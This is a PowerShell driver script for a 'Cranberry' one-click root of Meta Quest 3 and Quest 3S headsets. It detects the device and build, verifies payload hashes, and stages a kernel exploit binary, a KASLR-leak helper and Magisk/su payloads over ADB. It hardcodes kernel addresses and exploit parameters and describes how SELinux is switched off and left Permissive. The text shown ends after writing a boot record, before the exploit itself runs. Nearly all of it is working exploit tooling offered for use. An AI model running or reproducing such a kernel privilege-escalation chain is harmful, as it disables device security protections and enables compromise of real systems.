<#
.SYNOPSIS
  One-click Cranberry root for a Meta Quest 3 or Quest 3S on the verified
  builds.

.DESCRIPTION
  Auto-detects the headset profile from ro.product.device plus the kernel and
  build, then pushes the matching hardened exploit and cleaned runtime payload
  from this Release directory. If detection is inconclusive or mismatched, the
  script asks which headset to root and still refuses any kernel/build/codename
  that does not match the selected profile. It leaks the KASLR slide with one
  tracepoint-filter probe, runs the exploit, and waits for the on-device
  HorizonX Magisk payload and root session to finish. Existing Magisk manager
  packages are force-uninstalled before the bundled HorizonX Magisk manager
  (com.horizonx.magisk) is installed.

  The run is runtime-only: it writes to /data, /data/local/tmp, /data/adb and
  tmpfs only. No partition is formatted, flashed, remounted or written. SELinux
  ends Permissive on purpose and is left that way. The KASLR probe runs once
  per boot. The exploit may be attempted up to three times per boot: a clean
  stage-1 miss is retried automatically, while a stage-2/payload failure or
  the third miss requires a reboot. Before the probe the script writes a
  dedicated per-boot record to /data/local/tmp/.hx_cranberry_boot_record
  (checked before any root-active or SELinux check), so a second run on the
  same boot is refused even after a failed run, HorizonX unroot, or loss of
  the legacy exploit log. The host puts the headset display to sleep before
  the probe and checks its sleep state before each exploit attempt.

  Host work is batched to keep the flow fast: one shell call for the initial
  checks, one batched `adb push --sync` for staging (unchanged files are
  skipped), one shell call for the probe plus kernel-log tail, up to three for
  exploit launch/wait/log (one per attempt), one for the root checks, and one
  multi-file pull.

.PARAMETER Serial
  ADB serial. Defaults to $env:ANDROID_SERIAL, then to adb's single supported
  Quest 3 (eureka) or Quest 3S (panther).

.PARAMETER PayloadDir
  Directory containing the runtime payload assets (the cleaned scripts and
  the device helper binaries). Defaults to payload/ for Quest 3 or
  quest3s/payload/ for Quest 3S next to this Release directory.

.PARAMETER ExploitPath
  Local path of the compiled aarch64 exploit binary. Defaults to out/wq7x_run
  for Quest 3 or quest3s/out/wq7x_run for Quest 3S next to this Release
  directory.
#>
[CmdletBinding()]
param(
    [string]$Serial = $env:ANDROID_SERIAL,
    [string]$PayloadDir,
    [string]$ExploitPath
)

$ErrorActionPreference = 'Stop'
# A second ROOT.bat window must never start a second probe or batch of exploit
# attempts: two copies racing on the same boot are the one reliable way to
# break the single-probe/bounded-attempt rules. The OS releases this handle if
# the process is closed or killed.
$lockPath = Join-Path $env:TEMP 'cranberry-oneclick.lock'
try {
    $script:RunLock = [IO.File]::Open(
        $lockPath, [IO.FileMode]::OpenOrCreate, [IO.FileAccess]::ReadWrite, [IO.FileShare]::None
    )
} catch {
    Write-Host 'Another Cranberry ROOT.bat run is already active. Close it before retrying.' -ForegroundColor Yellow
    exit 1
}

$script:Touched = $false
$HostRetryCount = 5
$HostRetryDelayMs = 1500
$MaxExploitAttempts = 3
$ExploitRetryDelayMs = 1500

$ReleaseDir = Split-Path -Parent $PSScriptRoot
$Tmp = '/data/local/tmp'
$DeviceKernel = '5.10.252-ge3ce31dc3774'
$MaxSlide = [Convert]::ToUInt64('3f0000000000', 16)
$SlideAlign = [uint64]0x200000
$HelperSha256 = '343771e9a7429ce899b42a13d004155a143fc460fdcccaeffcfca0a144013b82'
$ApkSha256 = '5f5e8550bc963484c02f899219289b11c6beec4d5e19c6815c1145c91339c218'
$DeviceProfiles = @(
    [pscustomobject]@{
        Key = 'quest3'
        Label = 'Quest 3'
        Codename = 'eureka'
        Build = '53145330044500520'
        StaticCtype = [uint64][Convert]::ToUInt64('ffffffc009ee1d38', 16)
        ExploitArgs = '1600 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 8 1 5'
        AppendSlide = $false
    },
    [pscustomobject]@{
        Key = 'quest3s'
        Label = 'Quest 3S'
        Codename = 'panther'
        Build = '4183210031400610'
        StaticCtype = [uint64][Convert]::ToUInt64('ffffffc009edf178', 16)
        ExploitArgs = '16000 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 64 1 5'
        AppendSlide = $true
    }
)

# Lightweight phase timing, printed with the final proof.
$script:Total = [Diagnostics.Stopwatch]::StartNew()
$script:Phase = [Diagnostics.Stopwatch]::new()
$timings = [ordered]@{}
function Start-Phase {
    $script:Phase.Restart()
}
function Complete-Phase([string]$Name) {
    $script:Phase.Stop()
    $timings[$Name] = $script:Phase.Elapsed.TotalSeconds
}

function Write-Step([string]$Text) {
    Write-Host ''
    Write-Host "== $Text ==" -ForegroundColor Cyan
}

function Find-Adb {
    $bundled = Join-Path $ReleaseDir 'platform-tools\adb.exe'
    if (Test-Path -LiteralPath $bundled -PathType Leaf) { return $bundled }
    $sdkRoots = @($env:ANDROID_HOME, $env:ANDROID_SDK_ROOT)
    if ($env:LOCALAPPDATA) {
        $sdkRoots += (Join-Path $env:LOCALAPPDATA 'Android\Sdk')
    }
    foreach ($sdkRoot in $sdkRoots) {
        if (-not $sdkRoot) { continue }
        $candidate = Join-Path $sdkRoot 'platform-tools\adb.exe'
        if (Test-Path -LiteralPath $candidate -PathType Leaf) { return $candidate }
    }
    $command = Get-Command adb.exe -ErrorAction SilentlyContinue
    if (-not $command) {
        $command = Get-Command adb -ErrorAction SilentlyContinue
    }
    if ($command) { return $command.Source }
    throw 'adb.exe was not found. Reinstall the package with its bundled platform-tools folder, set ANDROID_HOME/ANDROID_SDK_ROOT, or add adb to PATH.'
}

$Adb = Find-Adb

function Resolve-AdbSerial {
    if ($script:Serial) { return $script:Serial }
    $lastSeen = ''
    for ($attempt = 1; $attempt -le $HostRetryCount; $attempt++) {
        $devicesText = ''
        try {
            $devicesText = Invoke-Adb -Arguments @('devices') -RetryCount 1
        } catch {
            $lastSeen = ($_.Exception.Message -replace "`n", ' ')
        }
        $serials = @()
        $states = @()
        foreach ($line in ($devicesText -split "`n")) {
            $trim = $line.Trim()
            if (-not $trim -or $trim -match '^List of devices attached' -or $trim.StartsWith('*')) { continue }
            if ($trim -match '^(\S+)\s+(\S.*)$') {
                $candidateSerial = $Matches[1]
                $state = $Matches[2].Trim()
                if ($state -eq 'device') { $serials += $candidateSerial }
                elseif ($state -match '^(offline|unauthorized|authorizing|recovery|sideload|bootloader|no permissions)') {
                    $states += ($candidateSerial + ' (' + $state + ')')
                }
            }
        }
        if ($serials.Count -eq 1) { return $serials[0] }
        if ($serials.Count -gt 1) {
            $known = @()
            foreach ($candidate in $serials) {
                $codename = (Invoke-Adb -Arguments @('-s', $candidate, 'shell', 'getprop ro.product.device') -AllowFailure).Trim()
                foreach ($deviceProfile in $DeviceProfiles) {
                    if ($codename -eq $deviceProfile.Codename) {
                        $known += $candidate
                        break
                    }
                }
            }
            if ($known.Count -eq 1) { return $known[0] }
            throw ("Multiple ADB devices are online. Pass -Serial <serial>; the supported " +
                "headsets are Quest 3 ('eureka') and Quest 3S ('panther'). Found: " +
                ($serials -join ', '))
        }
        if ($states.Count -gt 0) { $lastSeen = ($states -join ', ') }
        if ($attempt -lt $HostRetryCount) {
            Write-Host ("  No online ADB device yet (attempt {0}/{1}); waiting for USB or Wireless debugging..." -f $attempt, $HostRetryCount) -ForegroundColor Yellow
            Start-Sleep -Milliseconds $HostRetryDelayMs
        }
    }
    if ($lastSeen) {
        throw "No online ADB device (saw: $lastSeen). Authorize USB debugging or reconnect Wireless debugging, then retry."
    }
    throw 'No ADB device is online. Connect USB, enable Wireless debugging, then retry.'
}

function Resolve-DeviceProfile([string]$Device, [string]$Kernel, [string]$Build) {
    $exact = @($DeviceProfiles | Where-Object {
        $_.Codename -eq $Device -and $DeviceKernel -eq $Kernel -and $_.Build -eq $Build
    })
    if ($exact.Count -eq 1) {
        Write-Host ("  Auto-detected {0} ({1}) - kernel {2} build {3}" -f $exact[0].Label, $exact[0].Codename, $Kernel, $Build)
        return $exact[0]
    }
    Write-Host ("  Headset auto-detection was inconclusive or mismatched (device='{0}', kernel='{1}', build='{2}')." -f $Device, $Kernel, $Build) -ForegroundColor Yellow
    Write-Host '    1) Quest 3  (eureka)  build 53145330044500520'
    Write-Host '    2) Quest 3S (panther) build 4183210031400610'
    for ($ask = 0; $ask -lt 3; $ask++) {
        Write-Host 'Select the headset to root (enter 1 for Quest 3 or 2 for Quest 3S):'
        $choice = Read-Host
        if ($null -eq $choice -or -not $choice.Trim()) { break }
        switch -Regex ($choice.Trim().ToLowerInvariant()) {
            '^(1|q3|quest ?3|eureka)$' { return $DeviceProfiles[0] }
            '^(2|q3s|quest ?3s|panther)$' { return $DeviceProfiles[1] }
            default { Write-Host "  Invalid selection '$choice'. Enter 1 for Quest 3 or 2 for Quest 3S." -ForegroundColor Yellow }
        }
    }
    throw 'No valid headset selection was entered. Reconnect the headset or pass -Serial and retry.'
}

function Invoke-Adb {
    param(
        [Parameter(Mandatory)][string[]]$Arguments,
        [switch]$AllowFailure,
        [int]$RetryCount = $HostRetryCount
    )
    $full = @()
    if ($script:Serial) { $full += @('-s', $script:Serial) }
    $full += $Arguments
    # Retry only before the single probe has started. After $script:Touched is
    # set, a failed ADB call stops the run so no probe or exploit is repeated.
    $attempts = 1
    if (-not $script:Touched -and -not $AllowFailure) {
        $attempts = [Math]::Max(1, $RetryCount)
    }
    for ($attempt = 1; $attempt -le $attempts; $attempt++) {
        $previous = $ErrorActionPreference
        $ErrorActionPreference = 'Continue'
        $output = $null
        $code = 1
        try {
            $output = & $Adb @full 2>&1
            $code = $LASTEXITCODE
        } catch {
            $output = @($_.Exception.Message)
            $code = 1
        } finally {
            $ErrorActionPreference = $previous
        }
        $text = (($output | ForEach-Object { "$_" }) -join "`n") -replace "`r", ''
        if ($code -eq 0 -or $AllowFailure) {
            return $text
        }
        if ($attempt -lt $attempts) {
            $summary = ($text -split "`n" | Where-Object { $_.Trim() } | Select-Object -First 1)
            if (-not $summary) { $summary = 'no output' }
            if ($summary.Length -gt 140) { $summary = $summary.Substring(0, 140) + '...' }
            Write-Host ("  ADB {0} failed (attempt {1}/{2}, rc={3}); retrying in {4} ms: {5}" -f $Arguments[0], $attempt, $attempts, $code, $HostRetryDelayMs, $summary) -ForegroundColor Yellow
            Start-Sleep -Milliseconds $HostRetryDelayMs
            continue
        }
        throw "adb $($Arguments -join ' ') failed (rc=$code): $text"
    }
}

function Sh([string]$Command) {
    return (Invoke-Adb -Arguments @('shell', ($Command -replace "`r", ''))).Trim()
}

function ShSoft([string]$Command) {
    return (Invoke-Adb -Arguments @('shell', ($Command -replace "`r", '')) -AllowFailure).Trim()
}

function Push-File([string]$Local, [string]$Remote) {
    if (-not (Test-Path -LiteralPath $Local)) {
        throw "Missing local payload: $Local"
    }
    Invoke-Adb -Arguments @('push', $Local, $Remote) | Out-Null
}

function File-Sha256([string]$Path) {
    return (Get-FileHash -LiteralPath $Path -Algorithm SHA256).Hash.ToLowerInvariant()
}

function Hex([uint64]$Value) {
    return ('0x{0:x}' -f $Value)
}

# Parse "TAG=value" lines emitted by the on-device shell batches.
function Get-Marked([string]$Text, [string]$Name) {
    if ($Text -match ("(?m)^" + [regex]::Escape($Name) + "=(.*)$")) {
        return $Matches[1].Trim()
    }
    return ''
}

# Put the display to sleep and poll dumpsys power until it reports Asleep.
# KEYCODE_SLEEP (223) only puts the device to sleep; it never wakes it. ADB
# stays online while the display is off.
function Set-DeviceAsleep {
    $cmd = @'
input keyevent 223 >/dev/null 2>&1
i=0
state=unknown
while [ $i -lt 10 ]; do
  state=$(dumpsys power 2>/dev/null | grep 'mWakefulness=' | head -n 1)
  case "$state" in
    *Asleep*) echo SLEEP_STATE=Asleep; exit 0;;
  esac
  if [ $i -eq 2 ]; then input keyevent 223 >/dev/null 2>&1; fi
  sleep 0.4
  i=$((i+1))
done
echo SLEEP_STATE=Unknown
echo SLEEP_DETAIL=$state
'@
    $out = Sh $cmd
    $state = Get-Marked $out 'SLEEP_STATE'
    $detail = Get-Marked $out 'SLEEP_DETAIL'
    if (-not $detail -and $state -ne 'Asleep') {
        $detail = (($out -split "`n") | Where-Object { $_.Trim() } | Select-Object -Last 1)
    }
    return [pscustomobject]@{ Asleep = ($state -eq 'Asleep'); State = $state; Detail = $detail }
}

function Confirm-DeviceAsleep([string]$Context) {
    $sleep = Set-DeviceAsleep
    if ($sleep.Asleep) {
        Write-Host ("  display asleep (mWakefulness=Asleep) {0}" -f $Context)
        return $true
    }
    $detail = $sleep.Detail
    if (-not $detail) { $detail = 'no sleep state reported' }
    Write-Host ("  WARNING: could not confirm the display is asleep {0}: {1}" -f $Context, $detail) -ForegroundColor Yellow
    return $false
}

# Return the text between two marker lines (used for the batched verify read).
function Get-Between([string]$Text, [string]$Begin, [string]$End) {
    if ($Text -match ("(?s)" + [regex]::Escape($Begin) + "\n(.*?)\n?" + [regex]::Escape($End))) {
        return $Matches[1].Trim()
    }
    return ''
}

# Return one "===NAME===" section from the batched su output.
function Get-MarkerSection([string]$Text, [string]$Name) {
    $m = [regex]::Match($Text, '(?ms)^===' + [regex]::Escape($Name) + '===\r?\n(.*?)(?=^===|\z)')
    if ($m.Success) { return $m.Groups[1].Value.Trim() }
    return ''
}

# Parse the newest helper-generated process_preds+0x6c8 WARN from a kernel-log
# tail. Mirrors the exploit parser: only blocks from Comm: wq7x_kprobe carrying
# x28 count. Returns the newest x28, its timestamp (MM-DD HH:MM:SS), and how
# many matching blocks ended.
function Get-FilterWarn([string]$LogText) {
    $last = $null
    $lastStamp = ''
    $block = $null
    $blocks = 0
    foreach ($line in ($LogText -split "`n")) {
        if ($line -match 'WARNING: CPU:') {
            if ($null -ne $block -and $block.HasPreds -and $block.HasComm -and $block.X28 -ne 0) {
                $last = $block.X28
                $lastStamp = $block.Stamp
                $blocks++
            }
            $stamp = ''
            if ($line -match '^(\d\d-\d\d \d\d:\d\d:\d\d)') { $stamp = $Matches[1] }
            $block = [pscustomobject]@{
                HasPreds = ($line -match 'process_preds\+0x6c8')
                HasComm  = ($line -match 'Comm: wq7x_kprobe')
                X28      = [uint64]0
                Stamp    = $stamp
            }
            continue
        }
        if ($null -eq $block) { continue }
        if ($line -match '---\[ end trace') {
            if ($block.HasPreds -and $block.HasComm -and $block.X28 -ne 0) {
                $last = $block.X28
                $lastStamp = $block.Stamp
                $blocks++
            }
            $block = $null
            continue
        }
        if ($line -match 'Comm: wq7x_kprobe') { $block.HasComm = $true }
        if ($line -match 'x28:\s*([0-9a-fA-F]{8,16})') {
            $block.X28 = [Convert]::ToUInt64($Matches[1], 16)
        }
    }
    if ($null -ne $block -and $block.HasPreds -and $block.HasComm -and $block.X28 -ne 0) {
        $last = $block.X28
        $lastStamp = $block.Stamp
        $blocks++
    }
    return [pscustomobject]@{ X28 = $last; Blocks = $blocks; Stamp = $lastStamp }
}

# A clean stage-1 miss means the exploit ran to completion without touching
# the kernel target: the log has this boot's header, RECLAIM exited with
# SELinux still enforcing, EXPLOIT_RC=0, and no stage-1 hit/leak, stage-2,
# bridge, or payload markers. Only this case may be retried on the same boot.
function Test-CleanStage1Miss([string]$LogText, [string]$BootId) {
    if (-not $LogText -or -not $BootId) { return $false }
    if ($LogText -notmatch '(?m)^BOOT_ID actual=([0-9a-fA-F-]+)\b') { return $false }
    if ($Matches[1] -ne $BootId) { return $false }
    if ($LogText -notmatch '(?m)^EXPLOIT_RC=0\s*$') { return $false }
    if ($LogText -notmatch '(?m)^RECLAIM done\b[^\n]*\benforce_after=1\b') { return $false }
    foreach ($marker in @('STAGE1_HIT', 'STAGE1_LEAK', 'STAGE2_', 'CRANBERRY_PAYLOAD',
                          'BRIDGE_', 'SESSION_RC=', 'ROOT_RESULT')) {
        if ($LogText -match [regex]::Escape($marker)) { return $false }
    }
    return $true
}

# Re-check the device after a clean stage-1 miss before allowing another
# attempt on the same boot. Any change in boot, SELinux, root state, or a
# surviving worker refuses the retry.
function Assert-CleanMissDeviceState([string]$ExpectedBootId, [int]$Attempt) {
    $cmd = @'
echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
echo ENFORCE=$(getenforce)
echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)
echo SHELL_ID=$(id)
echo SU_ID=$(timeout 10 su -c id 2>/dev/null)
echo PROCS_BEGIN
ps -A -o pid,args
echo PROCS_END
'@
    $state = Sh $cmd
    $stateBoot = Get-Marked $state 'BOOT_ID'
    if ($stateBoot -ne $ExpectedBootId) {
        throw "Exploit attempt $Attempt was a clean stage-1 miss, but the boot id changed or is unreadable ('$stateBoot'). Start again on the current boot."
    }
    $enforce = Get-Marked $state 'ENFORCE'
    $enforceRaw = Get-Marked $state 'ENFORCE_RAW'
    if ($enforce -ne 'Enforcing' -or $enforceRaw -ne '1') {
        throw "Exploit attempt $Attempt was a clean stage-1 miss, but SELinux is '$enforce' (raw=$enforceRaw) afterward. Refusing to retry; reboot the headset."
    }
    $shellIdentity = Get-Marked $state 'SHELL_ID'
    $suId = Get-Marked $state 'SU_ID'
    if ($shellIdentity -match 'uid=0' -or $suId -match 'uid=0') {
        throw "Exploit attempt $Attempt was a clean stage-1 miss, but root appeared afterward. Refusing to retry; reboot the headset."
    }
    $procs = ''
    if ($state -match '(?s)PROCS_BEGIN\n(.*?)\nPROCS_END') { $procs = $Matches[1] }
    $busy = @()
    foreach ($line in ($procs -split "`n")) {
        if ($line -match 'wq7x_run|wq7x_kprobe') { $busy += $line.Trim() }
    }
    if ($busy.Count -gt 0) {
        throw ("Exploit attempt {0} was a clean stage-1 miss, but a previous probe/exploit process is still running: {1}. Refusing to retry; reboot the headset." -f $Attempt, ($busy -join '; '))
    }
}

try {
    $Serial = Resolve-AdbSerial
    $script:Serial = $Serial

    Start-Phase
    Write-Step 'Checking the headset'
    $precheckCmd = @'
echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
echo DEVICE=$(getprop ro.product.device)
echo KERNEL=$(uname -r)
echo BUILD=$(getprop ro.build.version.incremental)
echo RECORD_STATE=$(if [ -e /data/local/tmp/.hx_cranberry_boot_record ]; then if [ -r /data/local/tmp/.hx_cranberry_boot_record ] && [ -f /data/local/tmp/.hx_cranberry_boot_record ]; then echo present; else echo unreadable; fi; else echo absent; fi)
echo RECORD=$(head -n 1 /data/local/tmp/.hx_cranberry_boot_record 2>/dev/null)
echo SHELL_ID=$(id)
echo ENFORCE=$(getenforce)
echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)
echo SU_ID=$(timeout 10 su -c id 2>/dev/null)
echo PREV_BOOT=$(head -n 1 /data/local/tmp/cranberry_exploit.log 2>/dev/null)
echo PROCS_BEGIN
ps -A -o pid,args
echo PROCS_END
'@
    $pre = Sh $precheckCmd

    $bootId = Get-Marked $pre 'BOOT_ID'
    if (-not $bootId) { throw 'Could not read the boot id through ADB.' }
    $device = Get-Marked $pre 'DEVICE'
    $kernel = Get-Marked $pre 'KERNEL'
    $build = Get-Marked $pre 'BUILD'
    $DeviceProfile = Resolve-DeviceProfile $device $kernel $build
    if ($device -ne $DeviceProfile.Codename) {
        throw "Selected profile $($DeviceProfile.Label) requires device '$($DeviceProfile.Codename)'; this headset reports '$device'. Refusing to guess addresses."
    }
    if ($kernel -ne $DeviceKernel) {
        throw "Selected profile $($DeviceProfile.Label) is calibrated for $DeviceKernel only; this headset runs '$kernel'. Refusing to guess addresses."
    }
    if ($build -ne $DeviceProfile.Build) {
        throw "Selected profile $($DeviceProfile.Label) requires build $($DeviceProfile.Build); this headset is on '$build'. Refusing to guess addresses."
    }
    Write-Host "  $($DeviceProfile.Label) ($($DeviceProfile.Codename)) - kernel $kernel - build $build - boot $bootId"

    # The dedicated boot record is checked before the root-active, legacy-log
    # and SELinux checks. It is written before the probe and is never deleted
    # by staging, the exploit, or HorizonX's unroot, so a second run on the
    # same boot is refused even if the earlier run was interrupted halfway or
    # the legacy exploit log was removed.
    $recordState = Get-Marked $pre 'RECORD_STATE'
    $recordLine = Get-Marked $pre 'RECORD'
    if ($recordState -eq 'present') {
        if ($recordLine -notmatch '^HX_CRANBERRY_BOOT_RECORD v1 boot=([0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12})$') {
            throw "The Cranberry boot record /data/local/tmp/.hx_cranberry_boot_record is corrupt or unrecognized. Refusing to run on this boot. Reboot the headset; if this persists, delete that file over ADB and retry."
        }
        $recordBoot = $Matches[1]
        if ($recordBoot -eq $bootId) {
            throw "An exploit run is already recorded for this boot ($bootId) in /data/local/tmp/.hx_cranberry_boot_record. Reboot the headset before retrying."
        }
        Write-Host "  Ignoring stale Cranberry boot record from an earlier boot ($recordBoot)." -ForegroundColor Yellow
    } elseif ($recordState -eq 'unreadable') {
        throw "The Cranberry boot record /data/local/tmp/.hx_cranberry_boot_record exists but cannot be read. Refusing to run on this boot. Reboot the headset; if this persists, delete that file over ADB and retry."
    } elseif ($recordState -ne 'absent') {
        throw "Could not read the Cranberry boot record state ('$recordState'). Refusing to run without it."
    }

    # Older scripts kept the boot id only in cranberry_exploit.log, which
    # staging and every exploit attempt delete. A matching legacy header is
    # still refused before root-active or SELinux checks.
    $prevBootLine = Get-Marked $pre 'PREV_BOOT'
    if ($prevBootLine -match ("BOOT_ID actual=" + [regex]::Escape($bootId))) {
        throw "An exploit run is already recorded for this boot ($bootId) in /data/local/tmp/cranberry_exploit.log. Reboot the headset before retrying."
    }

    $shellIdentity = Get-Marked $pre 'SHELL_ID'
    $suId = Get-Marked $pre 'SU_ID'
    if ($shellIdentity -match 'uid=0' -or $suId -match 'uid=0') {
        Write-Host ''
        Write-Host 'Root is already active on this boot. Nothing to do.' -ForegroundColor Green
        Write-Host (($suId -split "`n" | Select-Object -First 1))
        exit 0
    }

    # Stage 2 clears enforcing by decrementing the packed selinux_state word
    # from 0x01010001 to 0x01010000. Starting from Permissive (0x01010000)
    # would decrement to 0x0100ffff and turn the enforcing byte back on.
    $enforce = Get-Marked $pre 'ENFORCE'
    $enforceRaw = Get-Marked $pre 'ENFORCE_RAW'
    if ($enforce -ne 'Enforcing' -or $enforceRaw -ne '1') {
        throw "SELinux is '$enforce' (raw=$enforceRaw) before the exploit. Cranberry must start from Enforcing on a fresh boot; reboot the headset and retry."
    }

    $procs = ''
    if ($pre -match '(?s)PROCS_BEGIN\n(.*?)\nPROCS_END') { $procs = $Matches[1] }
    $busy = @()
    foreach ($line in ($procs -split "`n")) {
        if ($line -match 'wq7x_run|wq7x_kprobe') {
            $busy += $line.Trim()
        }
    }
    if ($busy.Count -gt 0) {
        throw ("Another probe or exploit is already running: " + ($busy -join '; ') + '. Wait for it to finish or reboot.')
    }
    Complete-Phase 'precheck'

    if (-not $PayloadDir) {
        if ($DeviceProfile.Key -eq 'quest3s') { $PayloadDir = Join-Path $ReleaseDir 'quest3s/payload' }
        else { $PayloadDir = Join-Path $ReleaseDir 'payload' }
    }
    $PayloadDir = [IO.Path]::GetFullPath($PayloadDir)
    if (-not (Test-Path -LiteralPath $PayloadDir)) {
        throw "Runtime payload directory not found: $PayloadDir. Pass -PayloadDir explicitly."
    }
    if (-not $ExploitPath) {
        if ($DeviceProfile.Key -eq 'quest3s') { $ExploitPath = Join-Path $ReleaseDir 'quest3s/out/wq7x_run' }
        else { $ExploitPath = Join-Path $ReleaseDir 'out/wq7x_run' }
    }
    $ExploitPath = [IO.Path]::GetFullPath($ExploitPath)
    if (-not (Test-Path -LiteralPath $ExploitPath)) {
        throw "Exploit binary not found: $ExploitPath. Build it first with build.ps1 or pass -ExploitPath explicitly."
    }

    # Remote name -> local file. The exploit and helper are pushed under their
    # local basenames and renamed on device so the whole set can ride in one
    # batched `adb push --sync` call.
    $assets = [ordered]@{
        'wq7x_run'               = $ExploitPath
        'wq7x_kprobe'            = (Join-Path $PayloadDir 'filterprobe2')
        'cranberry_payload.sh'   = (Join-Path $PayloadDir 'cranberry_payload.sh')
        'session.sh'             = (Join-Path $PayloadDir 'session.sh')
        'singularity_magisk.sh'  = (Join-Path $PayloadDir 'singularity_magisk.sh')
        'guard.sh'               = (Join-Path $PayloadDir 'guard.sh')
        'librootbeer_su.so'      = (Join-Path $PayloadDir 'librootbeer_su.so')
        'HorizonX-Magisk.apk'    = (Join-Path $PayloadDir 'HorizonX-Magisk.apk')
        'asuid'                  = (Join-Path $PayloadDir 'asuid')
        'submount'               = (Join-Path $PayloadDir 'submount')
        'fixdir'                 = (Join-Path $PayloadDir 'fixdir')
        'rb_daemon'              = (Join-Path $PayloadDir 'rb_daemon')
        'rb_su'                  = (Join-Path $PayloadDir 'rb_su')
    }

    $localHashes = [ordered]@{}
    foreach ($name in $assets.Keys) {
        $localPath = $assets[$name]
        if (-not (Test-Path -LiteralPath $localPath)) {
            throw "Missing payload asset for $name : $localPath"
        }
        $localHashes[$name] = File-Sha256 $localPath
    }
    $helperHash = $localHashes['wq7x_kprobe']
    $apkHash = $localHashes['HorizonX-Magisk.apk']
    $exploitHash = $localHashes['wq7x_run']
    if ($helperHash -ne $HelperSha256) {
        throw "filterprobe2 SHA-256 mismatch: $helperHash (expected $HelperSha256)"
    }
    if ($apkHash -ne $ApkSha256) {
        throw "HorizonX-Magisk.apk SHA-256 mismatch: $apkHash (expected $ApkSha256)"
    }
    $magic = [IO.File]::ReadAllBytes($ExploitPath)
    if ($magic.Length -lt 4 -or $magic[0] -ne 0x7f -or $magic[1] -ne 0x45 -or $magic[2] -ne 0x4c -or $magic[3] -ne 0x46) {
        throw "Exploit binary is not an ELF executable: $ExploitPath"
    }
    Write-Host "  helper SHA-256 $helperHash"
    Write-Host "  manager APK SHA-256 $apkHash"
    Write-Host "  exploit SHA-256 $exploitHash"

    Start-Phase
    Write-Step 'Staging the Cranberry assets'
    $pushed = $false
    try {
        $pushArgs = @('push', '--sync') + @($assets.Values) + @("$Tmp/")
        $pushOut = Invoke-Adb -Arguments $pushArgs
        $pushed = $true
        $pushSummary = [regex]::Matches($pushOut, '(\d+) files? pushed, (\d+) skipped')
        if ($pushSummary.Count -gt 0) {
            $lastSummary = $pushSummary[$pushSummary.Count - 1]
            Write-Host ("  push --sync: {0} pushed, {1} skipped (already current)" -f $lastSummary.Groups[1].Value, $lastSummary.Groups[2].Value)
        } else {
            Write-Host "  push --sync: $($assets.Count) assets staged in $Tmp"
        }
    } catch {
        Write-Host '  adb push --sync unavailable; falling back to per-file pushes.' -ForegroundColor Yellow
    }
    if (-not $pushed) {
        foreach ($name in $assets.Keys) {
            $local = $assets[$name]
            Push-File -Local $local -Remote ("$Tmp/" + (Split-Path -Leaf $local))
        }
    }

    $renameLines = @()
    foreach ($name in $assets.Keys) {
        $leaf = Split-Path -Leaf $assets[$name]
        if ($leaf -ne $name) {
            $renameLines += "if [ -e $leaf ]; then mv -f $leaf $name || echo STAGE_MV_FAIL_$name; fi"
        }
    }
    $stageCmd = @'
cd /data/local/tmp || exit 1
__RENAME__
chmod 0777 /data/local/tmp 2>/dev/null
mkdir -p /data/local/tmp/rb 2>/dev/null
chmod 0777 /data/local/tmp/rb 2>/dev/null
chmod 755 wq7x_run wq7x_kprobe cranberry_payload.sh session.sh singularity_magisk.sh guard.sh asuid submount fixdir rb_daemon rb_su
chmod 644 librootbeer_su.so HorizonX-Magisk.apk
rm -f cranberry_exploit.log cranberry_kaslr.log test_payload_result session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log
: > session.log
: > rootbeer_payload_result
: > rootbeer_result
: > rootbeer_daemon.log
: > rootbeer_guard.log
chmod 0666 session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log
echo STAGE_DONE
'@
    $stageCmd = $stageCmd.Replace('__RENAME__', ($renameLines -join "`n"))
    $stageOut = Sh $stageCmd
    if ($stageOut -notmatch 'STAGE_DONE' -or $stageOut -match 'STAGE_MV_FAIL') {
        throw "Staging failed on the device: $stageOut"
    }

    $hashCmd = "cd $Tmp; sha256sum " + (($assets.Keys) -join ' ')
    $hashOut = Sh $hashCmd
    $remoteHashes = @{}
    foreach ($line in ($hashOut -split "`n")) {
        if ($line -match '^([0-9a-fA-F]{64})\s+(.+)$') {
            $remoteHashes[$Matches[2].Trim()] = $Matches[1].ToLowerInvariant()
        }
    }
    foreach ($name in $assets.Keys) {
        if ($remoteHashes[$name] -ne $localHashes[$name]) {
            throw "Staged hash mismatch for $Tmp/${name}: got '$($remoteHashes[$name])' expected $($localHashes[$name])"
        }
    }
    Write-Host "  All $($assets.Count) staged hashes match on the device." -ForegroundColor Green
    Complete-Phase 'staging'

    # Record this boot before the single-use probe. The record is written to a
    # temporary file, moved into place atomically and read back. From this
    # point on every failure path leaves the record behind, so a second probe
    # or exploit run on this boot is refused even if the exploit log is gone.
    Start-Phase
    Write-Step 'Recording this boot before the probe'
    $markerLine = "HX_CRANBERRY_BOOT_RECORD v1 boot=$bootId"
    $markerPath = "$Tmp/.hx_cranberry_boot_record"
    $markerTmp = "$Tmp/.hx_cranberry_boot_record.tmp"
    $markerCmd = @'
B=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
if [ "$B" != "__BOOT__" ]; then echo "MARKER_BOOT_CHANGED=$B"; exit 0; fi
rm -f __TMP__ 2>/dev/null
printf '%s\n' '__LINE__' > __TMP__ 2>/dev/null || { echo MARKER_WRITE_FAILED=1; exit 0; }
chmod 644 __TMP__ 2>/dev/null
mv -f __TMP__ __PATH__ 2>/dev/null || { echo MARKER_MOVE_FAILED=1; exit 0; }
echo MARKER_WRITTEN=1
cat __PATH__ 2>/dev/null
'@
    $markerCmd = $markerCmd.Replace('__BOOT__', $bootId).Replace('__TMP__', $markerTmp).Replace('__PATH__', $markerPath).Replace('__LINE__', $markerLine)
    $markerOut = Sh $markerCmd
    $markerBootChanged = Get-Marked $markerOut 'MARKER_BOOT_CHANGED'
    if ($markerBootChanged) {
        throw "The headset boot id changed before the probe (expected $bootId, now '$markerBootChanged'). Start again on the current boot."
    }
